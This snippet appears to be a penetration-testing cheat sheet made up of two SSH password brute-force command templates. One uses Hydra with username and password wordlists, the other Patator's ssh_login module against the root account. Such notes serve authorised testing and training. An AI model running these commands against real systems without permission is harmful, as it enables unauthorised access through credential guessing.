Hydra
``` bash
hydra -e nsr -L <username_wordlist> -P <password_wordlist> ssh://<target_IP> -T <threads>
```
Patator:
``` bash
patator ssh_login host=<IP> user=root password=FILE0 0=<password_location> -x ignore:mesg='Authentication failed.'
```
